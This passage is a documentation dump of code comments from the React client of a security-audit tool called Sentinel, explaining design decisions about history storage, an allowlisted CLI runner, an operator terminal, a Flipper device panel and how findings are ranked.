 * ===========================================================================
 *
 *  WHY THIS TINY HOOK EXISTS
 *    Two different features write to the same three values:
 *
 *      the file workspace (C3.2)  when you click a file, it loads that file's
 *                                 content and the findings attached to it
 *      the audit runner   (C4.2)  when an audit finishes, it writes the report
 *
 *    If either owned the state, the other would have to import it, and the two
 *    would depend on each other in a circle. Hoisting the shared values into
 *    their own hook breaks that: both depend on this, and this depends on
 *    nothing.
 *
 *    That is the general fix for a circular dependency - find what the two
 *    sides actually share, and give it its own home.
 */
```

## src/client/05-history/useAuditHistory.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C5.1  AUDIT HISTORY - past reports, grouped into sessions
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Keeps the last 50 reports in localStorage, grouped by "session".
 *
 *  WHAT A SESSION IS, AND WHY
 *    A codebase often gets uploaded in several parts. Without grouping, those
 *    audits read as unrelated entries in a flat list. A session ties them
 *    together so the history reads as ONE continuing report.
 *
 *    The session id is persisted, so a page refresh does not silently split a
 *    run in half. Starting a new one is deliberate - a button, not a timeout.
 *
 *  WHY IDS COME FROM newId() AND NOT crypto.randomUUID()
 *    Because calling it directly here produced a blank white page in Safari
 *    while working perfectly in Chrome - it throws outside a secure context,
 *    and this runs inside a useState initializer, so the throw unmounted the
 *    whole app. See src/lib/id.ts.
 *
 *  WHY EVERY localStorage CALL IS WRAPPED IN try/catch
 *    localStorage throws in private-browsing modes, when the quota is full,
 *    and when a browser is configured to block site data. None of those should
 *    take down the app: history is a convenience, not the product.
 *
 *  EDIT THIS FILE WHEN
 *    - you want more or fewer entries kept (HISTORY_LIMIT)
 *    - history should live on the server instead of the browser
 */
```

**Line 54** 

```
/* storage unavailable - fall through to a fresh id */
```

**Line 60** 

```
/* ignore */
```

**Line 70** 

```
// Corrupt JSON would break every render, so discard it rather than
```

**Line 71** 

```
// leaving the app permanently broken by one bad write.
```

**Line 81** 

```
/* ignore */
```

**Line 109** 

```
/* over quota - keep it in memory for this tab at least */
```

**Line 120** 

```
/* ignore */
```

**Line 124** 

```
/**
   * History grouped by session, newest first.
   *
   * Entries are already newest-first, so one pass is enough: start a new group
   * whenever the session id changes. O(n) in entries, no sorting needed.
   */
```

## src/client/06-tools/useCliRunner.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C6.2  CLI RUNNER - run an allowlisted scanner on the host
 * ===========================================================================
 *
 *  THE PRESETS ARE A UI CONVENIENCE, NOT A SECURITY CONTROL
 *    They exist so the common commands are one click away. They are NOT what
 *    keeps this safe - a user can type anything into the box, and the browser
 *    is not where that gets decided.
 *
 *    The real controls are all server-side (server sections 3.6 and 7.3): an
 *    operator-only gate, a feature switch that is off by default, shell
 *    metacharacter rejection, an exact allowlist, and execFile with no shell.
 *
 *    Keep the presets in sync with the server's ALLOWED_COMMANDS, but never
 *    mistake them for enforcement.
 *
 *  WHY ERRORS BECOME OUTPUT RATHER THAN AN ERROR STATE
 *    A scanner exiting non-zero is a normal RESULT - `npm audit` exits 1 when
 *    it finds vulnerabilities, which is precisely what the user wants to read.
 *    So a failure is rendered in the terminal pane, not as an app error.
 */
```

**Line 52** 

```
// Rendered in the terminal pane - see the header.
```

## src/client/06-tools/useUrlScan.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C6.1  URL SCAN - fetch a page, then offer to audit it
 * ===========================================================================
 *
 *  THE TWO-STEP FLOW, AND WHY IT IS TWO STEPS
 *    Fetching and auditing are separate actions on purpose. After the fetch
 *    the user is offered a box to paste BACKEND source into - because a page's
 *    HTML and JavaScript only show the client half of an application, and most
 *    interesting findings live on the server side.
 *
 *    Auditing immediately would remove that opportunity.
 *
 *  WHERE THE SAFETY LIVES
 *    Nothing here validates the URL. That is deliberate: the SERVER must be
 *    the one to refuse a private address (server section 3.3), because it is
 *    the machine doing the fetching. A check here would be advisory at best
 *    and trivially bypassed with curl.
 */
```

**Line 31** 

```
/** See useAuditRunner: a function, because a challenge token is single use. */
```

**Line 60** 

```
/**
   * The payload to audit: the fetched page, optionally with pasted source
   * appended under a clear marker so the model can tell the two apart.
   */
```

## src/client/07-screens/ErrorBoundary.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C7.2  ERROR BOUNDARY - never show a blank page again
 * ===========================================================================
 *
 *  WHY THIS EXISTS
 *    When a React component throws during render, React does not show a
 *    partial page. It unmounts the ENTIRE tree, leaving a blank white page and
 *    an error visible only in a console nobody has open.
 *
 *    This app has now produced that failure twice, from two unrelated causes:
 *
 *      1. Missing VITE_ variables made a module throw at import time.
 *      2. `crypto.randomUUID()` threw in Safari - which does not reliably
 *         treat http://localhost as a secure context - while working fine in
 *         Chrome. Same code, same server, same bundle, blank in one browser.
 *
 *    Both were fixed at the source. This is the net underneath: whatever
 *    throws next, the user gets a page that says something instead of nothing.
 *
 *  WHY IT IS A CLASS COMPONENT
 *    Not nostalgia - React has no hook equivalent. componentDidCatch and
 *    getDerivedStateFromError only exist on classes, so an error boundary is
 *    the one thing that still has to be written this way.
 *
 *  WHAT IT DELIBERATELY DOES NOT DO
 *    Catch errors in event handlers, timeouts, or async code. React boundaries
 *    only cover rendering, lifecycle, and constructors. A failed audit is
 *    handled where it happens (C4.2), not here.
 */
```

**Line 50** 

```
// Still log it - the console remains the best place for a stack trace.
```

## src/client/07-screens/GateScreens.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C7.1  GATE SCREENS - the three states before the app can render
 * ===========================================================================
 *
 *  WHAT THESE ARE
 *    Full-page states that REPLACE the app rather than appearing inside it.
 *    They live together because they share that property, and because seeing
 *    all three in one file makes the startup sequence obvious:
 *
 *      still loading     ->  spinner                      (transient)
 *      login required    ->  AuthGate                     (handled in App)
 *
 *  ONE SCREEN WAS DELETED HERE, AND THAT IS THE INTERESTING PART
 *    ConfigMissingScreen used to explain, at length, that the bundle had been
 *    built without VITE_SUPABASE_URL and VITE_SUPABASE_ANON_KEY - and that
 *    setting them now would not help, because VITE_ variables are inlined at
 *    BUILD time and the app had to be rebuilt. It existed because that
 *    failure was otherwise a BLANK WHITE PAGE with the cause visible only in
 *    a console nobody had open.
 *
 *    It is gone because the situation it explained can no longer arise. With
 *    Supabase retired, the client has NO build-time configuration at all: it
 *    talks to /api/auth on its own origin, and the session is a cookie the
 *    browser manages.
 *
 *    Deleting a screen because a whole class of failure stopped existing is a
 *    better outcome than writing a clearer version of it. The best error
 *    message is the one that can never be shown.
 */
```

## src/client/07-screens/NotFound.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C7.3  NOT FOUND - the page that says so
 * ===========================================================================
 *
 *  THE BUG THIS FIXES IS INVISIBLE, WHICH IS WHY IT SURVIVED
 *    The server serves index.html for any path it does not recognise, so that
 *    a hard refresh on a client-side route works. Correct for a single-page
 *    app, and it had a side effect nobody had looked at: a typo in the address
 *    bar loaded the full application as though nothing had happened.
 *
 *    Not an error, not a redirect, not a hint. The URL was wrong and the page
 *    looked completely normal, so the only way to notice was to remember what
 *    you had typed.
 *
 *  SO THE CLIENT DECIDES, BECAUSE ONLY THE CLIENT CAN
 *    The server cannot tell a real route from a typo without knowing every
 *    route the interface has - which would mean the route list living in two
 *    places and drifting. The client already knows, so it answers.
 *
 *    /api paths are different and are handled on the server (8.1): a program
 *    calling a mistyped endpoint should get JSON saying so, not a page.
 *
 *  NO ILLUSTRATION, NO JOKE
 *    A 404 is a small failure in the middle of somebody's task. It should say
 *    what happened, offer the way back, and get out of the way.
 */
```

**Line 59** 

```
/* Showing the path back is the difference between "something went
              wrong" and a message somebody can act on. Rendered as text by
              React, never as markup, so a crafted URL cannot inject anything. */
```

## src/client/07-screens/Privacy.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C7.2  PRIVACY - what leaves this machine, stated once, in public
 * ===========================================================================
 *
 *  WHY THIS PAGE EXISTS, AND WHY IT IS NOT BOILERPLATE
 *    Sentinel asks people to paste their source code into it. That source is
 *    then sent to a third-party model provider. The dependency checker sends
 *    a list of installed packages to a public advisory database. The security
 *    log records IP addresses.
 *
 *    Every one of those is defensible, and the reasoning for each is already
 *    written down carefully - in a code comment, where no user will ever read
 *    it. 3.11 argues at length that "a security tool that quietly exfiltrates
 *    its users' dependency graph to a third party would be a poor
 *    advertisement for itself". That argument was being made to nobody.
 *
 *    So this is that argument, moved to where the person affected by it can
 *    see it. For a tool whose entire pitch is that it tells you the truth
 *    about your own exposure, being vague about its own would be the single
 *    most damaging thing on the site.
 *
 *  IT DESCRIBES THE SOFTWARE, NOT A COMPANY
 *    Sentinel is run by whoever deployed it. This page says what the code
 *    does; it cannot say how long that operator keeps their database, and it
 *    does not pretend to. Where a setting changes the answer, the setting is
 *    named so a reader can ask the operator about it.
 *
 *  EDIT THIS FILE WHEN
 *    - a new outbound request is added anywhere in the server
 *    - a new column stores something about a person
 */
```

**Line 36** 

```
/** One row of the "what leaves this machine" table. */
```

**Line 92** 

```
/* ------------------------------------------------------------- */
```

**Line 150** 

```
/* ------------------------------------------------------------- */
```

**Line 184** 

```
/* ------------------------------------------------------------- */
```

**Line 201** 

```
/* ------------------------------------------------------------- */
```

## src/client/08-components/AppHeader.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.1  APP HEADER - identity, the shield, and everything else in a menu
 * ===========================================================================
 *
 *  WHAT WAS REMOVED, AND WHY
 *    The old header carried a dolphin emoji, "DSC-7", "BUILD-447" and
 *    "Anomaly Detection Active". None of them meant anything - they were
 *    decoration dressed as telemetry, which is worse than no telemetry
 *    because a reader has to work out that they are noise before ignoring
 *    them.
 *
 *  ONE PROMINENT CONTROL, THE REST IN A MENU
 *    The top bar used to be a row of five equal buttons (history, dev,
 *    privacy, sign-out...). Five equal controls means none of them reads as
 *    primary, and the row wraps on a phone. So the SHIELD - the operator
 *    terminal - is the one button that stays out front, because it is the
 *    thing an operator reaches for. History, Privacy and Sign-out fold into
 *    a single overflow menu; they are navigation, not the work.
 *
 *  THE SHIELD, NOT A "DEV MODE" TOGGLE
 *    The terminal sits behind a passphrase (C8.11). The header just opens the
 *    overlay; the lock lives there. A shoulder-surfer sees a shield, not a
 *    labelled "developer tools" hint at what is behind it.
 *
 *  EDIT THIS FILE WHEN
 *    - a control genuinely belongs at the top level of the app (in front of
 *      the menu), or the menu's contents change.
 */
```

**Line 35** 

```
/** True while the operator terminal overlay is open. */
```

**Line 40** 

```
/** Navigate to the privacy page without a full page load. */
```

**Line 49** 

```
/**
 * 32px tall, which is the smallest a control should be on a pointer device -
 * and every one of these has a visible label or an aria-label, so a screen
 * reader is not left reading "button".
 */
```

**Line 58** 

```
/** A row inside the overflow menu. Full width, left aligned, hover-lit. */
```

**Line 79** 

```
// Close the overflow menu on an outside click or Escape. A menu that only
```

**Line 80** 

```
// closes by re-clicking the trigger feels broken the first time you miss it.
```

**Line 109** 

```
/* The shield: the one control kept out front. Opens the operator
              terminal overlay, which then asks for the passphrase (C8.11).
              Hidden from public visitors - they have nothing behind it. */
```

**Line 129** 

```
/* Everything else - navigation, not the work - folds into one
              overflow menu so the bar stays a shield and a menu, not a row
              of five. */
```

## src/client/08-components/CliPanel.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.5  CLI PANEL - presets, a command box, and a terminal
 * ===========================================================================
 *
 *  THIS PANEL IS HIDDEN FROM VISITORS, NOT DISABLED
 *    It renders only when the server says CLI execution is enabled AND the
 *    user is signed in. Showing a disabled button would advertise a capability
 *    and invite people to probe it; showing nothing is both cleaner and
 *    quieter.
 *
 *    The hiding is cosmetic either way. /api/execute requires an allowlisted
 *    operator in every mode (server 5.2), so a visitor calling it directly
 *    gets a 401 regardless of what the UI drew.
 *
 *  "Send to Payload" IS THE USEFUL BIT
 *    Scanner output is exactly the kind of text worth auditing - a dependency
 *    report full of CVEs is a good payload. This wires one tool's output into
 *    the other's input in a single click.
 */
```

**Line 37** 

```
/* ---- presets: convenience only, never enforcement ---- */
```

**Line 77** 

```
/* ---- terminal ---- */
```

## src/client/08-components/ConsoleStrip.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.10  CONSOLE STRIP - the always-on terminal band
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    The 30px band pinned to the bottom. It is the cockpit's pulse: a green
 *    CORE light, the engine in use, the last latency, token spend, pending
 *    count, and a `$` prompt with the current command line and a blinking gold
 *    block cursor. It feels alive because it shows real state, not a canned
 *    animation.
 *
 *  WHY IT IS ALWAYS VISIBLE
 *    An operator should never wonder whether the tool is working. One glance at
 *    this strip answers it - the light is green, the engine is named, the
 *    cursor blinks. When an audit runs, the command line reflects it.
 *
 *  EDIT THIS FILE WHEN
 *    - a new piece of live state earns a place in the band.
 */
```

**Line 24** 

```
/** Findings on the current report, for the summary command line. */
```

**Line 28** 

```
/** A short target label, e.g. the active file or "payload". */
```

## src/client/08-components/DevicePanel.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.12  DEVICE PANEL - the Flipper, in the app
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Brings the V0.5 spike (scripts/flipper-spike.html, KEEP) into the product:
 *    feature-detect the transports, open a Flipper over Web Serial, run the RPC
 *    handshake, and show the raw stream the device sends back. Once the bundled
 *    decoder loads (F.4) it also reads system.info, browses and reads the SD
 *    card, mirrors the device screen live (F.5), emulates a capture, and hands a
 *    file to the audit with the context that says what it is (F.6).
 *
 *  THE RAW MONITOR IS ALWAYS THERE
 *    The hex/ascii monitor proves the LINK without decoding anything, so it shows
 *    from the first byte and stays useful if the decoder ever fails to load. The
 *    decoded tier is a bundled, eval-free static codec (F.4), so under a strict
 *    CSP it just works - no CDN, no runtime .proto parsing, no 'unsafe-eval'.
 *
 *  WHY OPERATOR ONLY
 *    Talking to a local device is in the same family as command execution: not
 *    for an anonymous demo visitor. The Connect control is gated on a session;
 *    the transport itself also refuses outside a secure Chromium context.
 *
 *  EDIT THIS FILE WHEN
 *    - a new decoded command is surfaced in the UI, or
 *    - the BLE transport lands beside the USB one.
 */
```

**Line 52** 

```
/** Screen colours: jaguar gold pixels on near-black, echoing the app's palette. */
```

**Line 57** 

```
/** False for a public demo visitor; the device path needs a session. */
```

**Line 59** 

```
/** Hand a file read off the device to the audit pipeline. */
```

**Line 63** 

```
/** Where a Flipper keeps user files; the SD card mounts here. */
```

**Line 66** 

```
/** Decode bytes as UTF-8 text, or null when they are clearly binary. */
```

**Line 68** 

```
// A NUL byte in the first kilobyte means binary; Flipper .nfc/.sub/.ir and
```

**Line 69** 

```
// BadUSB scripts are plain text and have none.
```

**Line 79** 

```
/** How many trailing bytes of the stream to keep for the monitor. */
```

**Line 114** 

```
// The decoded tier, present only when a .proto set is served (F.4). Null keeps
```

**Line 115** 

```
// the panel in the honest raw-monitor state.
```

**Line 120** 

```
// The file browser over the Flipper's SD card. Only meaningful once rpcReady.
```

**Line 126** 

```
// Live screen mirror (gui screen-stream, F.5).
```

**Line 133** 

```
// Diagnostics so a blank screen or empty read is legible in the log, not a
```

**Line 134** 

```
// silent nothing: whether the RPC stream has synced, and how many frames drew.
```

**Line 170** 

```
// Close the port if the panel unmounts mid-session, or a stale port leaks.
```

**Line 195** 

```
// Keep only the tail so a chatty device cannot grow memory without bound.
```

**Line 202** 

```
// Feed the decoded tier too, when it is wired. It ignores CLI garbage.
```

**Line 204** 

```
// Log the moment the framing locks on, so a stream that never syncs is
```

**Line 205** 

```
// visible rather than a silent blank.
```

**Line 221** 

```
// Build the decoded tier from the bundled static schema (F.4). It does no
```

**Line 222** 

```
// IO and no eval, so it works under the CSP; a failure here is unexpected,
```

**Line 223** 

```
// and we stay on the raw monitor rather than pretend we can decode.
```

**Line 260** 

```
// Directories first, then files, each alphabetical - the order a person
```

**Line 261** 

```
// expects, not the order the device happened to return.
```

**Line 342** 

```
/* capability pills - the honest feature-detect from the spike */
```

**Line 357** 

```
/* actions */
```

**Line 418** 

```
/* live screen mirror */
```

**Line 435** 

```
/* decoded device info, when a .proto set is present */
```

**Line 455** 

```
/* the file browser over the Flipper's SD card */
```

**Line 498** 

```
/* an opened file: what it is, a preview, and hand it to the audit */
```

**Line 532** 

```
/* recognised capture: the fields that matter, above the raw text */
```

**Line 556** 

```
/* the honest note: which tier is active */
```

**Line 577** 

```
/* raw byte monitor */
```

**Line 588** 

```
/* event log */
```

## src/client/08-components/FileExplorer.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.2  FILE EXPLORER - the uploaded folder, and what auditing it will cost
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    The collapsible file list, plus four strips above it that only appear
 *    when they have something to say:
 *
 *      estimator    tokens, cost, spend against budget    (operators only)
 *      budget warn  "covers 12 of 40 files"               (when short)
 *      oversized    files too big to audit at all
 *      batch stop   why an Audit All run halted early
 *
 *  WHY EACH ROW SHOWS A STATUS ICON
 *    The list doubles as coverage tracking. At a glance: what is audited, what
 *    is clean, what has findings, what failed, what is too big. That is only
 *    possible because findings are stored PER FILE (C3.2) rather than in one
 *    shared result.
 *
 *  THE COST FIELDS ARE CONDITIONAL, NOT MISSING
 *    Non-operators get a plain file count. `showCost` guards every price,
 *    token count and model name, because a public demo should not publish
 *    what it costs its owner to run.
 */
```

**Line 45** 

```
/**
 * Props are grouped rather than flat.
 *
 * This component took 25 positional props, which is a smell: it meant the
 * boundary was wrong, and every new field had to be threaded through App.tsx by
 * hand. Grouping them into three cohesive objects - the files, the run, the
 * money - makes the component's actual dependencies legible, and means adding a
 * cost field touches one type instead of three call sites.
 */
```

**Line 55** 

```
/** The uploaded files and what you can do to them. */
```

**Line 65** 

```
/** State of the current or last batch run. */
```

**Line 72** 

```
/** Everything priced. Null for non-operators - see C4.3. */
```

**Line 87** 

```
/** Server-imposed limits the list has to explain. */
```

**Line 106** 

```
// One flag, derived once: cost is shown only when the server sent pricing.
```

**Line 113** 

```
/* ---- header: counts, and the collapse toggle ---- */
```

**Line 133** 

```
/* ---- estimator: the budget, visible before committing to it ---- */
```

**Line 161** 

```
/* ---- warnings, each only when it applies ---- */
```

**Line 191** 

```
/* ---- the list itself ---- */
```

**Line 197** 

```
// A clickable <div> cannot be tabbed to and is announced as
```

**Line 198** 

```
// nothing. A <button> is focusable, Enter/Space-activated and
```

**Line 199** 

```
// announced correctly, for free. The nested Remove control is why
```

**Line 200** 

```
// this needs stopPropagation rather than nesting a button in a
```

**Line 201** 

```
// button - see below.
```

**Line 276** 

```
// do not also open the file
```

## src/client/08-components/HistoryPanel.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.7  HISTORY PANEL - past audits, grouped into sessions
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Renders the session groups from C5.1, newest first, with the current
 *    session marked.
 *
 *  WHY GROUPING IS WORTH THE COMPLEXITY
 *    A codebase is usually uploaded in several parts. Ungrouped, that reads as
 *    a dozen unrelated rows and you cannot tell which belong to the run you
 *    are doing right now. Grouped, the same data reads as one continuing
 *    report - which is what a user actually means by "the audit".
 */
```

**Line 98** 

```
/** The two buttons in the panel's toolbar. Kept here so they travel with it. */
```

## src/client/08-components/OperatorTerminal.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.13  OPERATOR TERMINAL - xterm.js over the shell WebSocket
 * ===========================================================================
 *
 *  WHAT IT IS
 *    A real terminal in the browser, wired to the PTY the server opens (8.5).
 *    Keystrokes go up the socket, output comes back, and a resize control keeps
 *    the remote tty the same size as the on-screen one - so vim, htop, tmux and
 *    ssh behave. It renders inside the shield overlay (C8.11) only when the
 *    server reports the shell is enabled AND the caller is an operator.
 *
 *  WHY THE SOCKET CARRIES NO TOKEN IN ITS URL
 *    The session is an HttpOnly cookie the browser attaches to the WebSocket
 *    upgrade on its own, and the server authenticates the upgrade from it (8.5).
 *    Putting a token in the URL would write it into logs and history; the cookie
 *    is the same path every other request already uses.
 *
 *  EDIT THIS FILE WHEN
 *    - the control-frame shape changes, or a second addon (links, search) is added.
 */
```

**Line 27** 

```
/** Build the ws:// or wss:// URL for the shell, same origin as the page. */
```

**Line 40** 

```
// Palette tuned to the app: near-black ground, bone text, jaguar-gold cursor.
```

**Line 62** 

```
// A NUL-prefixed JSON control frame, so it never collides with keystrokes.
```

**Line 95** 

```
/* already closing */
```

## src/client/08-components/PayloadEditor.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.8  PAYLOAD EDITOR - the textarea, and the character counter
 * ===========================================================================
 *
 *  WHY THE COUNTER CHANGES COLOUR
 *    Payload size is the one limit a user can hit by accident, and hitting it
 *    costs them a round trip and a 413. The counter goes amber at 50% and red
 *    at 80% of the cap, so the wall is visible before it is hit rather than
 *    after.
 *
 *    The cap comes from the SERVER (GET /api/runtime), not from a constant
 *    here - operators get 500,000 characters and demo visitors 50,000, and the
 *    UI must show whichever applies to this caller.
 */
```

## src/client/08-components/PayloadToolbar.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.3  PAYLOAD TOOLBAR - the tab bar, and the buttons that spend money
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    The three input tabs, and - on the payload tab - Files, Folder, Clear,
 *    Audit all, and Run Audit.
 *
 *  WHY "Audit all (N)" SHOWS A NUMBER
 *    N is how many files the remaining run budget actually covers, not how
 *    many are pending. A button that says "Audit all (40)" and then stops at
 *    12 has lied to the user. The count comes from the same arithmetic the
 *    batch runner uses (C4.3), so the two cannot disagree.
 *
 *  WHY THE TOOLTIP CHANGES BY ROLE
 *    Operators get the projected dollar cost. Everyone else gets a file count,
 *    because cost is operating detail a public demo should not publish.
 *
 *  THE HIDDEN FILE INPUTS
 *    <input type="file"> cannot be styled, so the real inputs are hidden and
 *    the visible buttons click them. `webkitdirectory` is what turns the
 *    second one into a folder picker - non-standard, but supported everywhere
 *    that matters.
 */
```

**Line 34** 

```
/** Kept for the tab set's shape; the terminal now lives behind the shield. */
```

## src/client/08-components/ReportPanel.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.6  REPORT PANEL - findings, ranked by expected loss
 * ===========================================================================
 *
 *  WHAT CHANGED, AND WHY IT IS NOT A COSMETIC CHANGE
 *    This used to render findings in whatever order the model returned them,
 *    as a stack of identical cards. Every finding looked equally important,
 *    which in a security tool is the one thing that must not be true - the
 *    product's entire job is saying what to fix first.
 *
 *    Now it triages. The worst one opens expanded, and a proportional bar
 *    shows the shape of the problem before you read a word.
 *
 *  ===========================================================================
 *  THE ORDER IS EXPECTED LOSS, NOT THE SEVERITY WORD (L.5)
 *  ===========================================================================
 *    This sorted by gravity_order until phase 10, which ranks by the label
 *    the model chose. That cannot answer "which of these four CRITICALs
 *    first", and worse, it treats two very different claims as equal: a
 *    committed AWS key matched against a published issuer prefix, and a
 *    possible injection in the opinion of a language model. Both may be
 *    labelled CRITICAL. One is a fact.
 *
 *    byRisk() ranks by P(real | detector) x impact x exposure, where P(real)
 *    is the Wilson LOWER BOUND of what that detector actually did on the
 *    labelled corpus. The review path (6.7) has ranked this way since phase
 *    7. Until now the maths shipped to GitHub reviewers and not to the person
 *    looking at the screen, which is the wrong way round: the screen is where
 *    most of the triage actually happens.
 *
 *  WHY THE EXPLANATION IS ON SCREEN AND NOT IN A TOOLTIP
 *    Ranking by expected loss means a HIGH can legitimately outrank a
 *    CRITICAL, and to a reader who cannot see why, that is indistinguishable
 *    from a bug. The first thing they will do is stop trusting the order,
 *    which throws away the entire point of computing it.
 *
 *    So every row carries its evidence, and the expanded view carries the
 *    sentence the score came from, with the numbers in it. A ranking a
 *    reviewer cannot interrogate is a ranking they will not trust, and
 *    rightly.
 *
 *  WHY THE COUNTS BAR IS ONE BAR AND NOT FIVE TILES
 *    Five tiles make the reader do arithmetic across boxes to work out
 *    whether this is mostly-fine or on fire. One proportional bar answers
 *    that in a glance, which is what a summary is for.
 *
 *  WHY THIS CAN STILL BE A DUMB COMPONENT
 *    The model is FORCED to answer in a fixed shape (src/constants.ts), so
 *    every field is guaranteed to exist. That is the payoff of forced
 *    function calling: if the model replied in prose, this could only print
 *    a paragraph.
 *
 *  EDIT THIS FILE WHEN
 *    - a finding needs another field shown
 *    - the empty, loading or error states need different words
 */
```

**Line 82** 

```
// ORDERED BY EXPECTED LOSS (L.5), not by the severity word. A reader works
```

**Line 83** 

```
// from the top and stops when they run out of attention, so the order is
```

**Line 84** 

```
// the part of the report that decides what actually gets fixed.
```

**Line 100** 

```
// The index is a safe key here: this list is re-sorted as a whole
```

**Line 101** 

```
// and never reordered in place, so a key cannot outlive its row.
```

**Line 126** 

```
/**
 * The verdict, and the shape of the problem.
 *
 * A clean result gets a genuinely different treatment rather than a green
 * version of the same banner: finding nothing is good news, and a report that
 * looks identical whether or not it found anything trains people to skim.
 */
```

**Line 175** 

```
/* One bar, proportional. Five tiles would make the reader do
          arithmetic to answer "how bad is this". */
```

**Line 198** 

```
/**
 * One finding.
 *
 * Collapsed to a single line by default, because a list of twenty expanded
 * cards is not a list you can scan. The worst one opens automatically, since
 * that is the one being opened anyway.
 */
```

**Line 276** 

```
/**
 * Whether this finding is a fact or an opinion.
 *
 * THE MOST IMPORTANT FIVE CHARACTERS ON THE ROW.
 *   A committed AWS key matched against a published issuer prefix and a
 *   possible injection in the opinion of a language model can both arrive
 *   labelled CRITICAL. Showing them identically asks the reader to treat a
 *   measurement and a guess as the same kind of claim.
 *
 *   This is the same 'certain' versus 'probable' distinction that decides
 *   what may fail a build in 6.7, which is exactly why it belongs on screen
 *   too: a reader deciding what to spend an afternoon on is making a smaller
 *   version of the same judgement.
 */
```

**Line 311** 

```
/**
 * The sentence the ranking came from.
 *
 * Ranking by expected loss means a HIGH can legitimately sit above a
 * CRITICAL. To a reader who cannot see why, that is indistinguishable from a
 * bug, and the reasonable response to a list you think is broken is to stop
 * reading it in order - which discards the whole point of computing a score.
 *
 * So the numbers are shown, not hidden behind a tooltip. Every one of them is
 * reconstructible from the sentence, which is the property that
 * "similarity 0.71" does not have.
 */
```

**Line 326** 

```
// cweUrl(), not a template literal built here.
```

**Line 327** 

```
//
```

**Line 328** 

```
//   Two reasons. A URL assembled inside a JSX attribute is a URL no
```

**Line 329** 

```
//   checker can find, so `npm run refs` could not verify it. And the old
```

**Line 330** 

```
//   version pasted whatever the model wrote straight into the path: a
```

**Line 331** 

```
//   finding with cwe "CWE-injection" rendered a link to a 404 that looked
```

**Line 332** 

```
//   exactly like a citation. cweUrl returns null instead.
```

**Line 353** 

```
/*
        WHERE THE REMEDIATION COMES FROM.

          The CWE link above is a classification, not a source: it names the
          weakness and prescribes nothing. Until this block existed the
          report showed only that link, which was easy to read as the
          authority behind the advice.

          When the corpus covers this weakness, the standards its fix was
          written from are named here. When it does not, NOTHING is shown -
          no substitute, no generic link - because a finding resting on the
          model alone should look like one.
      */
```

**Line 388** 

```
/**
 * The idle state.
 *
 * It says what to DO, not merely that nothing has happened. "System idle" is
 * a status; "drop a file in" is an instruction, and an empty screen is the
 * one place a person most needs one.
 */
```

**Line 420** 

```
/**
 * The error state.
 *
 * Shows the server's own message rather than a generic one. Every audit
 * failure an operator sees is a configuration or account problem THEY can
 * act on, and "An internal error occurred" is the message that made this
 * class of failure so hard to fix in the first place.
 */
```

## src/client/08-components/Telemetry.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.9  TELEMETRY STRIP - the cockpit's numbers, at a glance
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    The thin row under the command bar: FILES, AUDITED, SKIPPED, PENDING,
 *    TOKENS, EST COST, ENGINE. Label in small caps above, the value in tabular
 *    mono below so counts never jitter as they change. Anything "live" (the
 *    audited count while a run is going, the engine) reads phosphor green;
 *    everything else is bone.
 *
 *  WHY A STRIP AND NOT A CARD GRID
 *    A cockpit privileges density. Seven numbers in one 46px band tell an
 *    operator the state of the run without a scroll or a click, and the strip
 *    scrolls sideways on a phone rather than wrapping into a second row that
 *    would push the work down.
 *
 *  EDIT THIS FILE WHEN
 *    - a stat is added or the "live" rule for a stat changes.
 */
```

**Line 25** 

```
/** Phosphor green when true - reserved for genuinely live values. */
```

**Line 34** 

```
/** Pending output tokens, already summed by the cost hook. */
```

**Line 36** 

```
/** Estimated or spent USD; hidden for non-operators (showCost=false). */
```

## src/client/08-components/TerminalOverlay.tsx

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  C8.11  TERMINAL - the operator console, behind a passphrase
 * ===========================================================================
 *
 *  WHAT IT IS
 *    A full-screen overlay that holds the CLI panel (C8.5): scanner presets, a
 *    command box, and the output. Opened from the shield in the top bar, and
 *    locked behind a passphrase the operator sets - the "second password" that
 *    sits under the shield.
 *
 *  THE LOCK IS UX, NOT THE SECURITY BOUNDARY - AND THIS FILE SAYS SO
 *    /api/execute enforces an allowlisted operator SESSION on the server in
 *    every mode (server 5.2). A visitor who calls it directly gets a 401 no
 *    matter what this overlay drew. So this passphrase is friction and intent -
 *    it stops a shoulder-surfer or an unattended laptop from firing commands -
 *    not a secret that guards execution. It is checked client-side on purpose;
 *    treating it as real security would be the mistake the whole project
 *    refuses to make.
 *
 *    Because it is not a secret, the expected value is set in plain .env
 *    (TERMINAL_PASSPHRASE) and served to operators via /api/runtime (7.5) - not
 *    read from a VITE_ env, which would inline it into the public bundle AND
 *    pretend it was a server secret, wrong twice. The constant below is only the
